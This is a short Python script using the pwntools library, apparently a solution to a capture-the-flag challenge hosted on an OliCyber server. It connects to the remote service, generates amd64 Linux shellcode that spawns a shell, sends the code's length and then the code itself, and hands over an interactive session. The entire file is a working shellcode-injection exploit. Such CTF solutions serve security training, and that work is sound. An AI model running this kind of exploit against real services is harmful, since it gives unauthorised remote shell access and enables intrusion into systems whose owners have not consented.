from pwn import *

r = remote("software-20.challs.olicyber.it", 13003)

asm_code = shellcraft.amd64.linux.sh()
shellcode = asm(asm_code, arch='amd64')


r.sendline(b"")
r.sendlineafter(b"(max 4096): ",str(len(shellcode)).encode())

r.send(shellcode)

r.interactive()